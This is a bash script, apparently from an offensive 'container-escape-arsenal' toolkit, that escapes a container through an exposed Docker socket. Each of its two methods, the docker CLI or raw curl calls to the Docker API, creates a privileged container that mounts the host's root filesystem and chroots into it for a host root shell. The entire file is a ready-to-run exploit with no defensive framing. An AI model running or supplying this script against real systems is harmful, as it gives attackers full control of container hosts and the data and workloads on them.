#!/bin/bash
# =============================================================================
# docker_socket_escape.sh - Docker Socket Container Escape
# container-escape-arsenal v1.0.0
# =============================================================================

if [ ! -S /var/run/docker.sock ]; then
    echo "[-] Docker socket not found at /var/run/docker.sock"
    exit 1
fi
echo "[+] Docker socket found!"

DOCKER_API="http://v1.41"
SOCK="/var/run/docker.sock"

# --- Method 1: docker CLI ---
if command -v docker &>/dev/null; then
    echo "[+] Docker CLI available - spawning privileged container..."
    docker run -it --rm \
        --privileged \
        --net=host \
        -v /:/host \
        alpine:latest \
        chroot /host /bin/bash
    exit 0
fi

# --- Method 2: curl + Docker API ---
echo "[*] No docker CLI - using raw API..."

# List images
echo "[*] Available images:"
curl -s --unix-socket "$SOCK" "$DOCKER_API/images/json" \
    | python3 -c "import sys,json; [print(i.get('RepoTags',[''])[0]) for i in json.load(sys.stdin)]" 2>/dev/null

# Create and start a privileged container
echo "[*] Creating escape container..."
CONTAINER_ID=$(curl -s --unix-socket "$SOCK" \
    -X POST "$DOCKER_API/containers/create" \
    -H "Content-Type: application/json" \
    -d '{
        "Image": "alpine:latest",
        "Cmd": ["/bin/sh", "-c", "chroot /host /bin/bash"],
        "HostConfig": {
            "Binds": ["/:/host"],
            "Privileged": true,
            "NetworkMode": "host"
        }
    }' | python3 -c "import sys,json; d=json.load(sys.stdin); print(d.get('Id','')[:12])" 2>/dev/null)

if [ -n "$CONTAINER_ID" ]; then
    echo "[+] Container created: $CONTAINER_ID"
    curl -s --unix-socket "$SOCK" -X POST "$DOCKER_API/containers/$CONTAINER_ID/start"
    echo "[+] Container started - connecting..."
    curl -s --unix-socket "$SOCK" \
        -X POST "$DOCKER_API/containers/$CONTAINER_ID/attach?stream=1&stdout=1&stderr=1&stdin=1"
else
    echo "[-] Failed to create container"
    echo "[!] Try pulling alpine first or use a locally available image"
fi
